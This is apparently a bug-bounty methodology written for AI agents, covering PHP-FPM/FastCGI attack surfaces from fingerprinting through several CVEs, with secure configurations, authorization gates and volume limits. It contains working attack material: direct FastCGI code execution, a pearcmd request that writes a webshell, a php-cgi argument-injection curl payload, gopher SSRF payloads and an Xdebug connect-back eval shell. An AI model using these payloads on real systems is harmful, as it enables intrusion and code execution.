---
technology: "PHP-FPM / FastCGI"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: web-platforms
evidence: "12 writeups (see ../internal coverage ledger)"
source: "corpus-mined methodology v1.0; enrichment pass 3 (2026-12-02) extended to the FastAPI-exemplar standard"
last-refresh: 2026-12-02
provenance: "corpus-mined from 12 writeups in the writeup corpus + upstream-verified: CVE.org CVE-2019-11043 record (PHP Group CNA: 7.1.x<7.1.33, 7.2.x<7.2.24, 7.3.x<7.3.11), php.net install.fpm + pool configuration references (listen, pm.status_path default unset, ping.path), serverfault/stackoverflow operator references for cgi-fcgi status invocation, public CVE-2025-49132/pearcmd PoCs and writeups (config-create argv technique, Debian vs /usr/local PEAR paths). Accessed 2026-11-12. Pass 2 extension 2026-11-12: Phase 8 (Xdebug remote debugging -> DBGp eval RCE) added — setting names/defaults/triggers verified against xdebug.org step-debugging and all-settings docs (XDEBUG_SESSION_START trigger + cookie, xdebug.client_port 9003 default, discover_client_host no-filter warning, X-Forwarded-For precedence); exploitation shape from a phpinfo-disclosed Xdebug 2.6.0 with remote support enabled. Pass 3 extension 2026-12-02: raised to the FastAPI-methodology standard — added triage table, config/code VULNERABLE-SECURE pairs, noise/scope discipline, verified CVE quick table, falsifiable-claims closeout, References. Current-year technique added as Phase 9 (CVE-2026-129289 PHP-FPM request smuggling via unread request body, CVSS 8.1/9.2, fixed 8.2.36/8.3.37/8.4.28/8.5.13, disclosed 2026-11-19) verified against the php-src GHSA-qc49-hpvq-g2w6 record, Red Hat CVE page + RHSB-2026-020 bulletin, and Ostorlab mechanism writeup; Phase 10 (CVE-2024-4577 php-cgi argument injection, Windows best-fit, GHSA-3qgc-jrrr-25jv, fixed 8.1.29/8.2.20/8.3.8) verified against the PHP advisory/DEVCORE lineage to CVE-2012-1823. php-fpm status/ping defaults re-verified against php.net install.fpm.configuration (pm.status_path/ping.path default none, ping.response default pong)."
---

Companion page: [[php-fpm|PHP-FPM / FastCGI overview]] — what the service is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# PHP-FPM / FastCGI Bug Bounty Methodology

**Scope:** PHP-FPM as a service — pool configuration, the FastCGI listener (TCP 9000 / unix sockets), front-proxy forwarding rules, the built-in status/ping pages, and FPM-environment PHP configuration (`PHP_VALUE`, `register_argc_argv`, `cgi.fix_pathinfo`), plus the Xdebug remote-debugger extension that rides the same PHP runtime (Phase 8). **Out of scope:** PHP-language bugs with no FPM dependency, the web servers themselves (http-proxy unit), specific CMS/app CVEs (wordpress/drupal units) — this file covers the layer that executes the PHP.

**Authorization:** presume written permission. Direct-FCGI phases execute code on the target as the pool user — that is full-foothold territory; a protocol probe that only sets `SCRIPT_NAME=/status` is safe, but plan anything beyond it like the shell it is.

## Where the money is (triage priority)

The FPM layer has one defining property — **the listener authenticates nothing; whoever speaks FastCGI to it chooses the script and can rewrite PHP's config per request** — and almost every high-severity finding is a different route to that peer position. Rank by how directly a path reaches it:

| Priority | Class | Phase | Typical FPM shape | Severity |
|---|---|---|---|---|
| 1 | Direct FastCGI protocol access | 5 | SSRF-to-9000, misbound `listen 0.0.0.0:9000`, container-network pivot → `SCRIPT_FILENAME`+`PHP_VALUE` = code as pool user | Critical |
| 2 | Request smuggling via unread body (CVE-2026-129289) | 9 | nginx/Apache/HAProxy reuse backend conns + app opens `php://input` unread → forged FCGI request runs attacker PHP | Critical |
| 3 | nginx path-info underflow (CVE-2019-11043) | 4 | `fastcgi_split_path_info ^…$` + PHP 7.1/7.2/7.3 in range + reachable `PATH_INFO` | Critical |
| 4 | pearcmd LFI→write→RCE | 7 | include-primitive + `register_argc_argv=On` + PEAR on disk | High–Critical |
| 5 | php-cgi argument injection (CVE-2024-4577) | 10 | Windows + php-cgi (not FPM) + best-fit codepage | Critical |
| 6 | Xdebug DBGp eval RCE | 8 | `phpinfo()` shows xdebug remote/debug on + route-back to you | Critical |
| 7 | Per-user / per-app socket tenant crossing | 2–3 | `/run/php/php7.3-fpm-<user>.sock` identity boundary read from nginx config | High |
| 8 | Config/identity loot | 3 | `pool.d` `user=`, `listen=`, `php_admin_value[]`; nginx `SCRIPT_FILENAME` semantics | Med (amplifier) |
| 9 | Status / ping info disclosure | 6 | `pm.status_path` reachable; last-request URIs with query-string secrets | Low–Med |
| 10 | 502-behavior / version fingerprint | 1 | crash-to-502, `X-Powered-By`, process string | Info (gates the rest) |

Phase 1–3 build the target map; Phases 4, 5, 7, 9 are where the payouts are; 6, 8, 10 round out coverage or depend on a specific stack. Work them roughly in this order on a fresh FPM target, but let what you can actually *reach* (a TCP listener? an SSRF? only the front proxy?) pick the phase.

## Decision tree (one screen)

1. FPM confirmed (process list, `X-Powered-By: PHP-FPM`, `502 Bad Gateway` behavior, nginx `fastcgi_pass`) → Phase 2.
2. Can read nginx config / pool.d → Phase 3 (config loot: listener location, pool identity, `fastcgi_split_path_info` presence).
3. Front is nginx + PHP 7.1–7.3 in CVE range + `fastcgi_split_path_info` anchored regexp → Phase 4 (CVE-2019-11043).
4. Any network/SSRF path to the listener (TCP port, not socket-only) → Phase 5 (direct FCGI protocol).
5. LFI on the box with `register_argc_argv=On` and PEAR installed → Phase 7 (pearcmd write-RCE).
6. `phpinfo()` shows `xdebug` with remote/debug mode enabled and the target can route back to you → Phase 8 (Xdebug DBGp RCE).
7. Front proxy reuses backend connections to FPM (nginx `fastcgi_keep_conn on`, Apache `enablereuse=on`, HAProxy/LSAPI pools) + app opens `php://input` + PHP below the Nov-2026 patch line → Phase 9 (CVE-2026-129289 request smuggling).
8. `php-cgi.exe`/php-cgi in **CGI mode on Windows** (not FPM) with a best-fit codepage (Chinese/Japanese locale) → Phase 10 (CVE-2024-4577 argument injection). Confirm the SAPI is CGI, not FPM, first — this is the one phase that is *not* an FPM bug.

## Phase 1 — Fingerprinting

```bash
ps aux | grep php-fpm          # "php-fpm: master process (/etc/php/7.4/fpm/php-fpm.conf)" (field-observed)
curl -sI http://example.com/   # X-Powered-By: PHP-FPM/7.1  (field-observed)
```

Port truth: `9000/tcp open cslistener?` is NOT evidence — bare 9000 listeners also occur for gRPC, authentik, and Portainer. Confirm with process output, `phpinfo()` artifacts, or the 502-behavior test below. A deliberately-crashable input (`?file[]=x` array-vs-string TypeError) answered by `502 Bad Gateway` means nginx's FPM worker died — PHP confirmed, execution-adjacent (field-observed).

## Phase 2 — Listener location

```bash
ss -tlnp | grep -E '9000|php'        # TCP-bound pools
ls -la /run/php/                     # socket-bound pools: php7.3-fpm-michael.sock (per-user!)
grep -R "fastcgi_pass\|listen " /etc/nginx/ /etc/php/*/fpm/pool.d/
```

Observed forms: unix socket `/run/php/php-fpm.sock`, per-app socket `/run/php-fpm-librenms.sock` (app-named), per-user socket `/run/php/php7.3-fpm-michael.sock` (a tenant boundary), internal TCP `127.0.0.1:9000` reachable only after pivot (field-observed). Docker stacks: `0.0.0.0:9000->9000` container maps.

## Phase 3 — Config loot table

- nginx block: `fastcgi_pass` (where), `fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name` vs `$realpath_root…` (path semantics), presence/shape of `fastcgi_split_path_info ^(.+\.php)(/.+)$` (CVE-2019-11043 gate), `include snippets/fastcgi-php.conf` / `fastcgi_params`.
- `pool.d/www.conf`: `user=`/`group=` (execution identity), `listen=` (TCP vs socket), `pm.status_path`, `ping.path`, `php_admin_value[]` hard limits (observed: one pool ran as user `victor`, upgrading a www-data foothold to a named user).
- `php.ini`: `cgi.fix_pathinfo`, `register_argc_argv`, `open_basedir`, `disable_functions`, `include_path` (PEAR location for Phase 7).

## Phase 4 — CVE-2019-11043 (nginx + fastcgi_split_path_info underflow)

Gates — ALL required (upstream CVE record; one observed engagement exploited them, another correctly rejected them):
1. nginx forwards to PHP-FPM with `fastcgi_split_path_info` using a regexp starting `^` and ending `$`;
2. `PATH_INFO` can be attacker-controlled (no `try_files` neutralization);
3. PHP 7.1.x < 7.1.33, 7.2.x < 7.2.24, or 7.3.x < 7.3.11.

Exploitation: the public Go exploit (phuip-fpizdam) drives the underflow by repeated requests with `%0a` in the path until a PHP value write lands in FCGI space — typically manifesting as `auto_prepend_file` execution. Field note: one engagement applied exactly these gates and correctly REJECTED the CVE (wrong front server) — record your negative gates too; they are report content.

The misconfiguration is a nginx split-path regexp that forwards `PATH_INFO` without a `try_files` existence check:

```nginx
# VULNERABLE — anchored regexp + no try_files; PATH_INFO reaches a short path
location ~ [^/]\.php(/|$) {
    fastcgi_split_path_info ^(.+?\.php)(/.*)$;   # ^…$ anchored — the CVE gate
    fastcgi_pass  unix:/run/php/php7.3-fpm.sock;
    fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
    # no `try_files $fastcgi_script_name =404;` — the underflow survives
}

# SECURE — upstream's recommended guard rejects paths that don't resolve to a file
location ~ [^/]\.php(/|$) {
    fastcgi_split_path_info ^(.+?\.php)(/.*)$;
    try_files $fastcgi_script_name =404;          # neutralizes the crafted PATH_INFO
    fastcgi_pass  unix:/run/php/php7.3-fpm.sock;
    fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
}
```

**Decision point:** PHP ≥ 7.3.11 (or 7.2.24 / 7.1.33) → stop, out of range regardless of nginx config. Patched PHP + anchored regexp is a hardening note, not a bug. **Evidence to capture:** the exact PHP patch version (from `X-Powered-By`, phpinfo, or the response to a crafted request), the nginx `fastcgi_split_path_info` line verbatim, and one request/response pair showing the `auto_prepend_file` write landing (the exploit prints the working query-string offset). Run the exploit against a single worker, not the pool at volume — the underflow spawns workers and a flood is an availability event.

## Phase 5 — Direct FastCGI protocol attack (SSRF / pivot / misbound listener)

Whoever connects to the listener IS the trusted peer. Requirements: TCP listener (SSRF/pivot reachable), one known readable PHP file path as the execution vehicle.

```bash
# status probe first (safe, no code exec): works even when pm.status_path is set
SCRIPT_NAME=/status SCRIPT_FILENAME=/status REQUEST_METHOD=GET cgi-fcgi -bind -connect 127.0.0.1:9000

# arbitrary PHP as the pool user (observed: fpm.py shape)
python3 fpm.py 127.0.0.1 /var/www/developers/index.php -c '<?php system("id");?>'
```

The FCGI client sets `SCRIPT_FILENAME` to the known file and injects `PHP_VALUE` (e.g. `auto_prepend_file=php://input` + `allow_url_include=On`) so the body executes regardless of the file's content. For SSRF-only access, gopher-payload generators (Gopherus fastcgi mode) serialize the same request as a `gopher://127.0.0.1:9000/...` URL. Any file works — the point is you control interpreter config, not file choice.

**Expected outputs / decision points:**
- Status probe returns a `pool:` / `process manager:` body → listener confirmed FPM and reachable; proceed. A silently-dropped connection or a `Primary script unknown` means the parameter set was wrong (often `SCRIPT_FILENAME` pointing at a nonexistent path), not that FPM is absent — fix the path, do not conclude "not vulnerable".
- `SCRIPT_FILENAME` must name a file that **exists on disk** and PHP is willing to open; `security.limit_extensions` (default `.php`) rejects non-`.php` targets. If every `.php` you try returns `Access denied`, the pool restricts extensions — pick a real `.php`.
- First proof should be read-only (`<?php echo 1+1;?>` or `phpversion()`), not `system()` — confirm execution before you touch the OS.

```ini
; VULNERABLE pool — world-reachable TCP listener, no extension limit
listen = 0.0.0.0:9000
; (no listen.allowed_clients, no security.limit_extensions override)

; SECURE pool — socket (or loopback) + client allowlist + extension limit
listen = /run/php/php8.3-fpm.sock          ; or 127.0.0.1:9000
listen.allowed_clients = 127.0.0.1          ; ignored for unix sockets; set for TCP
security.limit_extensions = .php            ; default; keep it
```

**Evidence to capture:** the listener address and type (socket vs TCP — a unix-socket-only pool is NOT remotely reachable and the finding is pivot-dependent), the pool `user`/`group` from `pool.d` (RCE "as www-data" vs "as a named user" changes severity), and one request→response pair with a benign command (`id`). Name how you reached the listener (SSRF primitive, misbinding, or local pivot) — that is the actual bug; the FCGI client is just the tool.

## Phase 6 — Status and ping pages

`pm.status_path` (default: none — nothing is a status page until an admin sets it) and `ping.path` (default: none; `ping.response` default `pong`) answer to matching `SCRIPT_NAME`/`SCRIPT_FILENAME` — through the web server (`location ~ ^/(status|ping)$` fastcgi block) or via Phase 5's direct bind. Value: pool name, process-manager mode, active/idle counts, and per-request last-URI rows. `?json` / `?html` / `?full` change format; `?full` adds the per-process table with each worker's **last request URI and method** — the real leak, because those URIs carry query strings.

```bash
# via the web server, if a status location is published
curl -s 'http://example.com/status?full&json'
# direct, no web server (works even when only reachable over the socket/port)
SCRIPT_NAME=/status SCRIPT_FILENAME=/status QUERY_STRING='full&json' \
  REQUEST_METHOD=GET cgi-fcgi -bind -connect 127.0.0.1:9000
```

**Decision point:** empty/absent → not configured, no finding. Present but only aggregate counts → low/info. Present with `?full` last-URI rows that contain tokens, session IDs, or API keys in the query string → the severity rides on those secrets, quote them redacted. **Evidence to capture:** the format-toggle you used, the pool name, and a redacted excerpt of any URI carrying a secret. Report as low-severity info disclosure unless URIs carry secrets — do not poll the endpoint in a loop to harvest URIs; one `?full` snapshot is the evidence.

## Phase 7 — pearcmd.php: LFI → file-write → RCE

The PEAR CLI entry script turns an include-primitive into a file write, no FPM protocol needed (field-observed):

```text
GET /vulnerable-include?+config-create+/<payload.php>+&locale=../../../../../../usr/share/php/PEAR&namespace=pearcmd
payload form: <?=system($_GET[c]);?> written to a writable path (e.g. /tmp), then include it
```

Gates: `register_argc_argv=On` (query string becomes argv; check any exposed `phpinfo()`), PEAR present in `include_path` (Debian: `/usr/share/php/`; source/Docker builds: `/usr/local/lib/php/` — one engagement had to correct the path for an openSUSE layout `/usr/share/php/PEAR`). Success signal: response body starting `CONFIGURATION (CHANNEL PEAR.PHP.NET)` — the config dump itself. Stage 2 includes the written file; commands run as the FPM pool user (observed: `wwwrun`).

```ini
; VULNERABLE php.ini — the gate that turns the query string into argv
register_argc_argv = On          ; $argv populated for non-CLI SAPIs → pearcmd reads it
; and pearcmd.php sits in include_path (Debian /usr/share/php, Docker /usr/local/lib/php)

; SECURE — either gate alone closes it
register_argc_argv = Off         ; pearcmd gets no argv; config-create is inert
; OR: PEAR removed from production images (it ships in no app's runtime path by need)
; OR: allow_url_include = Off and open_basedir scoped so the staged file can't be included
```

**Decision point:** `register_argc_argv=Off` → technique dead, move on. `On` but no PEAR on disk and no writable include target → inert. Confirm all three (argv gate, pearcmd path, a writable+includable output path) before firing. **This is a state-changing action — it writes a file to the target filesystem.** Gate it explicitly in your notes, write to a scratch path you can clean up (e.g. `/tmp/<random>.php`), and remove it after proof. **Evidence to capture:** the `register_argc_argv` value (quote the phpinfo row), the exact PEAR path you resolved, the `CONFIGURATION (CHANNEL PEAR.PHP.NET)` success line, the written file path, and one stage-2 request running a benign command (`id`) as the pool user. Record the cleanup.

## Phase 8 — Xdebug remote debugging: the step debugger as RCE

Xdebug is the PHP debugger extension, not an FPM feature — it rides any PHP runtime — but it surfaces exactly where this file's loot lives: the `phpinfo()` page. A readable `info.php` shows the `xdebug` section with version and settings; the rows that matter:

```ini
; Xdebug 2.x names                            ; Xdebug 3.x names (renamed)
xdebug.remote_enable = 1                       xdebug.mode = debug
xdebug.remote_connect_back = 1                 xdebug.discover_client_host = 1
xdebug.remote_host = <ide-ip>                  xdebug.client_host = <ide-ip>
xdebug.remote_port = 9000                      xdebug.client_port = 9003
```

The connection direction is the whole bug: on a triggered request the **PHP process connects out to the "IDE"** and then speaks DBGp — a debugger protocol whose `eval` command executes arbitrary PHP as the web server user, with no authentication anywhere in the protocol. With connect-back enabled (`remote_connect_back`/`discover_client_host`) the extension connects to the address it believes the request came from — and `X-Forwarded-For` is consulted before `REMOTE_ADDR`, with upstream documenting that no filter exists: anybody who can reach the web server can start a session. Without connect-back it dials the configured `remote_host`/`client_host` (a stale developer workstation address is often still routable inside the network).

Trigger any PHP page with `?XDEBUG_SESSION_START=name` (this also sets the `XDEBUG_SESSION` cookie, so every subsequent request debugs; `xdebug.start_with_request=yes` in config makes even the trigger unnecessary), then drive the protocol from your listener:

```bash
./xdebug-shell.py --local-host=<your-ip-visible-to-target> --url=http://198.51.100.x/info.php
# DBGp init packet arrives on connect-back; eval payloads run as the web user
```

The field shape: a phpinfo page disclosing `Xdebug v2.6.0` with remote support enabled in its settings table, exploited from a pivoted position by pointing the tool at the VPN-side interface address. Requirements: the target must be able to route back to you (same segment, VPN, or tunnel address), and any PHP file serves as the trigger URL. Report as unauthenticated RCE; remediation is `xdebug.mode=off` (2.x: `xdebug.remote_enable=0`) or removing the extension from production images.

## Phase 9 — CVE-2026-129289: PHP-FPM request smuggling via an unread request body

The current-year headline, and the first FPM-native unauthenticated-RCE class since 2019-11043. Disclosed 2026-11-19 (php-src GHSA-qc49-hpvq-g2w6); Red Hat scores it CVSS 3.1 **8.1** (`AV:N/AC:H/PR:N/UI:N/C:H/I:H/A:H`, CWE-444), the aggregated advisory batch cites CVSS 4.0 **9.2**. It needs no memory corruption, no leak, no race.

**The mechanism (two defects that compose):** PHP-FPM's request shutdown is supposed to *drain* any unread request-body bytes before the FastCGI connection is reused. The drain sat behind a check that only ran when the body stream was untouched — and opening `php://input` marks the body as touched, so the drain is **skipped** even when the app never finished reading it. The leftover body bytes stay on the kept-alive connection. On the next request over that same connection, the FastCGI parser resets its "bytes remaining" counter to zero without checking that the previous record was complete, so it parses those leftover bytes as the **start of a brand-new FastCGI request** — a `BEGIN_REQUEST` + `PARAMS` + `STDIN` sequence the front proxy never saw and never applied routing or auth to. Whoever shaped the leftover bytes gets to set `SCRIPT_FILENAME`, `REMOTE_ADDR`, and `PHP_ADMIN_VALUE` (e.g. `allow_url_include=1` + `auto_prepend_file=php://input`) on that smuggled request.

**Gates — ALL required:**
1. Requests reach PHP through **PHP-FPM** (FastCGI), not mod_php or CLI — confirm `Server API → FPM/FastCGI`.
2. The front end **reuses backend connections**: nginx `fastcgi_keep_conn on` (default off), Apache `mod_proxy_fcgi` `enablereuse=on` (default off), or an HAProxy/LSAPI pool that keeps the backend open. *Stock nginx/Apache that close the backend each request are not affected.*
3. The app **opens `php://input` and does not read it to completion** before the request ends — common in frameworks that create the input stream before routing/auth, and on error/limit/shutdown paths.
4. PHP in range: **8.2.0–8.2.35, 8.3.0–8.3.36, 8.4.0–8.4.27, 8.5.0–8.5.12** (code inspection suggests the drain gap reaches back to 5.6.0). Fixed in **8.2.36 / 8.3.37 / 8.4.28 / 8.5.13**; 8.6.0 shipped clean the same day.

```bash
# Gate-check from a readable config (recon, not exploitation)
nginx -T 2>/dev/null | grep -n fastcgi_keep_conn      # present+`on` = reuse enabled
apachectl -S 2>/dev/null | grep -i fcgi               # look for enablereuse=on
# App-side candidates: any route that opens the body without consuming it
grep -RIl "php://input" /var/www 2>/dev/null          # a lead, not proof
```

**Decision point:** connection reuse OFF (the stock default) → the smuggle channel does not exist; this is not your bug no matter the PHP version. Reuse ON but PHP already patched → hardening note only. All four gates → a smuggled request is demonstrable, but the proof is a **protocol-desync exploit against a shared backend connection**: that is a destructive, state-touching, potentially cross-victim action (a poisoned persistent `PHP_ADMIN_VALUE` can affect *later* requests served by the same worker). Treat it like the RCE it is — explicit authorization, lowest possible volume, and do not leave `auto_prepend_file`/`allow_url_include` set on a worker you cannot recycle.

**Evidence to capture:** `php-fpm -v` and `php-fpm -i | grep 'Server API'`; the front-proxy reuse directive verbatim; the version-gate math; and — if authorized to demonstrate — one smuggled-request proof showing a script executed by FPM with **no matching entry in the front-proxy access log** (the signature of a request the proxy never routed). Vendor published no IOCs; a worker older than your patch still runs vulnerable code, so note worker start times. **Mitigation to recommend:** disable backend connection reuse (`fastcgi_keep_conn off` / `enablereuse=off`), keep FPM/LSAPI listeners off untrusted networks, and patch — reading `php://input` to completion helps but upstream calls it unreliable as a sole fix. A paired companion row, **CVE-2026-129291** (PHP-FPM epoll use-after-free → *local* privilege escalation), ships in the same release; it is a local-only impact, not a remote channel.

## Phase 10 — CVE-2024-4577: php-cgi argument injection (Windows CGI, not FPM)

Scope caveat: this is the **CGI SAPI (`php-cgi`), not FPM** — included because this file covers the FastCGI/CGI layer and operators routinely meet `php-cgi` behind the same proxies. A patch-bypass of the classic CVE-2012-1823, it is >1 year old (June 2024) but still defines a live technique, so one line of lineage and the method: on **Windows**, when the active codepage uses a "best-fit" mapping (Chinese 936, Japanese 932, and similar locales), a soft hyphen `0xAD` is silently converted to a real `-` (0x2D) as the command line is built — letting a query string inject `php-cgi` command-line switches. `-d` sets arbitrary ini directives, so `allow_url_include=1` + `auto_prepend_file=php://input` turns the request body into executed PHP.

**Gates:** Windows host; PHP running as `php-cgi` in CGI mode (Apache `Action`/`ScriptAlias` to `php-cgi.exe`, XAMPP's default); a best-fit codepage locale. Affected PHP < 8.1.29, < 8.2.20, < 8.3.8; fixed in 8.1.29 / 8.2.20 / 8.3.8 (GHSA-3qgc-jrrr-25jv). Linux/FPM stacks are out of scope for this one.

```bash
# Benign confirmation — inject -d to echo the PHP version, no code run
curl -s --data '<?php echo PHP_VERSION;?>' \
  'http://example.com/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input'
# soft-hyphen (%AD) best-fits to '-'; body executes only on a vulnerable best-fit locale
```

**Decision point:** confirm the SAPI is CGI (`php-cgi`), not FPM — against FPM this URL just 404s or runs nothing; the best-fit conversion is a Windows-console behavior that FPM never invokes. **Evidence to capture:** the `Server API → CGI/FastCGI` fingerprint, the OS/codepage signal, and one benign `PHP_VERSION` echo before any OS command. Remediation: patch, or move off `php-cgi` to FPM / mod_php.

## Disclosure notes

- Direct-FCGI execution claims must name the listener path (socket vs TCP) and pool user from `pool.d` — "RCE as www-data" vs "as named user" changes severity.
- CVE-2019-11043: version-gate to the exact PHP patch levels and quote the nginx regexp; a `fastcgi_split_path_info` presence alone is not the bug.
- Status page disclosure: severity rides on whether request URIs contain secrets (tokens, API keys in GET).
- Negative gates are findings: "CVE-2019-11043 not applicable (Apache front)" is hardening-relevant and stops the next tester re-litigating it.

## Noise and scope discipline — what NOT to do at volume

Every productive FPM technique here is single-request or low-volume by nature; the failure mode is an operator who treats the listener like a fuzz target. The specific don'ts:

- **Do not flood the CVE-2019-11043 exploit.** The underflow spawns FPM workers; running it in a loop is an availability event, not a cleaner proof. One successful offset is the finding.
- **Do not demonstrate CVE-2026-129289 by hammering the kept-alive connection.** It is a protocol desync on a *shared* backend connection — a poisoned persistent `PHP_ADMIN_VALUE` can land on another user's request. One authorized, recoverable proof; never a campaign.
- **Do not port-scan the internal network off an SSRF.** A single request to the known FPM listener (or one benign status probe) is the PoC for Phase 5; broad internal scanning is almost always out of scope and is the fastest way to get a program to pause you.
- **Do not poll the status page in a loop** to harvest last-request URIs from other users — that is both noisy and a privacy problem. One `?full` snapshot is the evidence.
- **Do not leave gadgets armed.** pearcmd writes a file; the FCGI/smuggling phases can set `auto_prepend_file`/`allow_url_include` on a worker. Write to a scratch path, prove with a benign command (`id`, `phpversion()`), then clean up and recycle the worker where you can. Record the cleanup in the report.
- **Do not run `system()` before a read-only echo.** Confirm execution with arithmetic or `PHP_VERSION` first; reach for OS commands only once execution is established and only to the depth the proof needs.
- **Bare port 9000 is not a finding.** Resist reporting "FastCGI exposed" off an nmap `cslistener` hit alone — it collides with gRPC, authentik, and Portainer (Phase 1). Fingerprint, then report.

The throughline: the FPM listener trusts its peer absolutely, so every probe beyond a status read is execution-adjacent. Pace accordingly, gate state-changing steps explicitly, and keep volume at the floor that proves the point.

## Verified CVE quick table

Weighted to the live techniques above; verify the exact deployed patch level (container images and distro backports diverge from upstream version strings). CVEs older than ~1 year carry one line of context only — the method, not the archaeology.

| Component | CVE | Problem (attacker view) | Fixed | Phase |
|---|---|---|---|---|
| PHP-FPM | CVE-2026-129289 | Unread `php://input` body left on a reused FastCGI connection → next request parsed from leftover bytes = unauthenticated smuggled request / RCE as the worker. Needs backend connection reuse + an app that opens the body unread. CVSS 3.1 **8.1** (batch cites 4.0 9.2), CWE-444 | 8.2.36 / 8.3.37 / 8.4.28 / 8.5.13 | 9 |
| PHP-FPM | CVE-2026-129291 | epoll use-after-free → **local** privilege escalation; same Nov-2026 release. Local-only, not a remote channel | 8.2.36 / 8.3.37 / 8.4.28 / 8.5.13 | 9 (companion) |
| php-cgi (CGI SAPI, Windows) | CVE-2024-4577 | Best-fit codepage turns `%AD` soft-hyphen into `-`, injecting `php-cgi` switches (`-d auto_prepend_file=php://input`) → RCE. Patch-bypass of CVE-2012-1823; Windows + best-fit locale only | 8.1.29 / 8.2.20 / 8.3.8 | 10 |
| nginx + PHP-FPM | CVE-2019-11043 | `fastcgi_split_path_info` anchored regexp + crafted `PATH_INFO` (`%0a`) underflow writes into FCGI data → RCE. One line: the 2019 classic, exploited and correctly-rejected in the field | PHP 7.1.33 / 7.2.24 / 7.3.11 | 4 |
| Pterodactyl Panel (pearcmd vector) | CVE-2025-49132 | App-level unauthenticated path that drives the pearcmd `config-create` write-to-RCE primitive (locale traversal + `namespace=pearcmd`); the gadget, not FPM itself, is the lesson for Phase 7 | Panel 1.11.11 | 7 (technique) |

Notes: the Nov-2026 batch patched ~18 PHP CVEs across the engine, sessions, FPM, and CGI; the two FPM rows above are the ones that define FPM-layer technique (the rest are PHP-language bugs out of this file's scope). An unsupported branch (≤ 8.1) gets no upstream fix — gate on whether a distro or third-party (Ondřej Surý, hardened-container) backport applies, not on the raw version string.

## Coverage closeout — falsifiable claims

Be able to defend "done." Frame each line as a claim you actively tried to *disprove*; a claim you attacked and could not break is evidence, a ticked box is not. Record the method, the gate values, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The FPM listener is reachable from an attacker position | every path to it (SSRF, misbinding, pivot) dead-ends; TCP listener is loopback/socket-only with a client allowlist (Phase 2, 5) |
| A direct FastCGI peer can choose the script and rewrite PHP config | no reachable listener, or `security.limit_extensions` + identity constrain it to harmless execution (Phase 5) |
| nginx forwarding is exploitable via CVE-2019-11043 | PHP ≥ patched level, or `try_files` neutralizes `PATH_INFO`, or the front is not nginx+anchored-regexp (Phase 4) |
| The stack is smugglable via CVE-2026-129289 | backend connection reuse is off (stock default), or PHP is patched, or no route opens the body unread (Phase 9) |
| An include-primitive reaches RCE through pearcmd | `register_argc_argv=Off`, or no PEAR on disk, or no writable+includable target (Phase 7) |
| A debugger path hands over eval | no `phpinfo()`-disclosed Xdebug with remote on, or the target cannot route back to you (Phase 8) |
| The status/ping surface leaks secrets | not configured, or `?full` URIs carry no tokens/keys (Phase 6) |
| The listener's identity is weaker than the web user | `pool.d user=` is a constrained/named account, not a shared high-privilege one (Phase 3) |

The claims you can rarely close from outside: whether a *reused* backend connection exists when you cannot read the proxy config (Phase 9 gate 2), and the app-side "opens the body unread" condition (gate 3) — name both as config facts to confirm with the customer rather than asserting from the wire. A unix-socket-only pool caps Phase 5 at "pivot-dependent," which is a property of the deployment, not a clean bill for the application.

## Appendix A — Tool mapping (prose)

- **cgi-fcgi** (libfcgi) — raw FastCGI binds: status probes and parameter experiments with `-bind -connect <addr>`.
- **fpm.py / public FCGI exploit scripts** — direct-protocol PHP execution via `SCRIPT_FILENAME` + `PHP_VALUE` (field-confirmed shape).
- **Gopherus** — generates `gopher://` FastCGI payloads for SSRF-only access to TCP pools.
- **phuip-fpizdam** — the CVE-2019-11043 underflow exploit (Go).
- **Metasploit `exploit/windows/http/php_cgi_arg_injection_rce_cve_2024_4577`** — Phase 10 argument injection against Windows `php-cgi` on a best-fit locale.
- **config-readers (`nginx -T`, `apachectl -S`, `php-fpm -i`)** — Phase 9 gate-checks: backend connection reuse and `Server API` confirmation. No public exploit tool is linked from the CVE-2026-129289 advisory; the proof is a hand-built FastCGI desync, so reach for the raw FCGI client (`cgi-fcgi`, `fpm.py`) plus a keep-alive front proxy under your control.
- **xdebug-shell** (gteissier) — DBGp session driver for Phase 8: listens as the IDE on the connect-back address and sends `eval` payloads (field-observed).
- **curl** — status/ping pages, pearcmd stage requests (raw sockets or curl `--path-as-is` where encoding matters).
- **ps / ss / grep** — listener and pool discovery (`php-fpm: master process`, `ss -tlnp`, `/run/php/` sockets).
- **hashcat / John** — out of scope here; FPM loot is config and identity, not hashes.

## References

Primary sources consulted for the 2026-12-02 enrichment pass; version gates, defaults, and flag semantics are grounded here.

- php.net — FastCGI Process Manager install/configuration (`pm.status_path`/`ping.path` default none, `ping.response` default `pong`, `listen`, `security.limit_extensions`) — https://www.php.net/manual/en/install.fpm.configuration.php
- php.net — FPM installation (`register_argc_argv`, SAPI model) — https://www.php.net/manual/en/install.fpm.php
- CVE.org / PHP Group CNA — CVE-2019-11043 record (PHP 7.1.x<7.1.33, 7.2.x<7.2.24, 7.3.x<7.3.11) — https://www.cve.org/CVERecord?id=CVE-2019-11043
- PHP php-src security advisory GHSA-qc49-hpvq-g2w6 — CVE-2026-129289 PHP-FPM request smuggling via unread request body — https://github.com/php/php-src/security/advisories/GHSA-qc49-hpvq-g2w6
- Red Hat — CVE-2026-129289 (CVSS 3.1 8.1, CWE-444; mitigation: disable FastCGI backend connection reuse) — https://access.redhat.com/security/cve/cve-2026-129289
- Red Hat Security Bulletin RHSB-2026-020 — November 2026 PHP release, backend-connection-reuse mitigation (`fastcgi_keep_conn`, `enablereuse`) — https://access.redhat.com/security/vulnerabilities/RHSB-2026-020
- Ostorlab — CVE-2026-129289 mechanism writeup (drain-skip on `php://input`, FastCGI parser reset, fixed 8.2.36/8.3.37/8.4.28/8.5.13) — https://blog.ostorlab.co/php-fpm-request-smuggling-rce-cve-2026-129289.html
- BleepingComputer — PHP November 2026 security update (18 CVEs; CVE-2026-129291 FPM epoll UAF local privesc) — https://www.bleepingcomputer.com/news/security/php-security-updates-fix-18-flaws-including-critical-rce-bugs/
- PHP php-src security advisory GHSA-3qgc-jrrr-25jv — CVE-2024-4577 php-cgi argument injection (Windows best-fit), fixed 8.1.29/8.2.20/8.3.8 — https://github.com/php/php-src/security/advisories/GHSA-3qgc-jrrr-25jv
